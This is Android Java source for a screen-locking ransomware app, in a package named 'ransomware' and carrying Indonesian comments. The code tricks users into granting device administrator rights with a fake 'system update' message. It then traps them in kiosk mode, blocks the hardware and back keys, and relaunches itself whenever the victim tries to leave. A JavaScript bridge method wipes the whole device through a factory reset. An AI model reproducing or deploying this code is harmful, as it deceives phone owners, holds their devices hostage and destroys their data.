package com.ariel.ransomware;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;

public class MainActivity extends Activity {
    private WebView webView;
    private DevicePolicyManager dpm;
    private ComponentName adminComponent;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        adminComponent = new ComponentName(this, DeviceAdmin.class);

        // Cek izin Device Admin, kalau belum ada, minta
        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System update requires administrator privileges.");
            startActivity(intent);
        } else {
            // Kalau udah aktif, langsung Lock Task (Kiosk Mode)
            startLockTask();
        }

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setMediaPlaybackRequiresUserGesture(false); 
        webView.setWebViewClient(new WebViewClient());
        
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);
    }

    public class DeviceInfo {
        @JavascriptInterface public String getBrand() { return Build.BRAND; }
        @JavascriptInterface public String getModel() { return Build.MODEL; }
        @JavascriptInterface public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        
        @JavascriptInterface 
        public void unlockAndWipe() {
            runOnUiThread(() -> {
                try {
                    // Matiin kiosk mode
                    stopLockTask();
                    
                    // Hapus data & uninstall
                    if (dpm.isAdminActive(adminComponent)) {
                        dpm.wipeData(0); 
                    } else {
                        Intent uninstallIntent = new Intent(Intent.ACTION_DELETE);
                        uninstallIntent.setData(Uri.parse("package:" + getPackageName()));
                        startActivity(uninstallIntent);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                finishAffinity();
            });
        }
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; // Block all hardware keys
    }

    @Override
    public void onBackPressed() {
        // Block back
    }

    @Override
    protected void onPause() {
        super.onPause();
        // Balik ke depan kalau korban kabur
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    @Override
    protected void onUserLeaveHint() {
        super.onUserLeaveHint();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }
}
